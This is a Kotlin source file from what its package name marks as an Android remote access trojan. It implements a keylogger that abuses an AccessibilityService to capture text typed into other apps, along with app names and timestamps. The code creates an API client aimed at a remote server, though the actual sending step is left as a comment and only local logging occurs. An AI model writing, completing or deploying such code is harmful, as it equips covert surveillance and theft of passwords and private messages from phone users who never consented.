package com.rudrax.rat.sensors

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Context
import android.view.accessibility.AccessibilityEvent
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.KeylogEntry
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class KeyLoggerSensor(private val context: Context, private val apiClient: ApiClient) {
    
    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false
    private val keyBuffer = StringBuilder()
    
    fun start() {
        isRunning = true
        // In real implementation, this would use AccessibilityService
        // For now, placeholder
        android.util.Log.d("KeyLoggerSensor", "KeyLogger started")
    }
    
    fun stop() {
        isRunning = false
        scope.cancel()
    }
    
    fun onKeyEvent(event: AccessibilityEvent) {
        if (!isRunning) return
        
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.joinToString("") ?: return
            val packageName = event.packageName?.toString() ?: "unknown"
            
            val entry = KeylogEntry(
                text = text,
                app_package = packageName,
                timestamp = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
                    .format(Date())
            )
            
            // Send via socket
            android.util.Log.d("KeyLoggerSensor", "Keylog: $text from $packageName")
        }
    }
}

// Accessibility Service implementation
class KeyLoggerAccessibilityService : AccessibilityService() {
    
    private lateinit var keyLoggerSensor: KeyLoggerSensor
    
    override fun onServiceConnected() {
        super.onServiceConnected()
        
        val serviceInfo = serviceInfo ?: AccessibilityServiceInfo()
        serviceInfo.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
        serviceInfo.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
        serviceInfo.notificationTimeout = 100
        
        keyLoggerSensor = KeyLoggerSensor(this, ApiClient("https://rat.lalitpandit.in"))
        keyLoggerSensor.start()
    }
    
    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (::keyLoggerSensor.isInitialized) {
            keyLoggerSensor.onKeyEvent(event)
        }
    }
    
    override fun onInterrupt() {
        if (::keyLoggerSensor.isInitialized) {
            keyLoggerSensor.stop()
        }
    }
}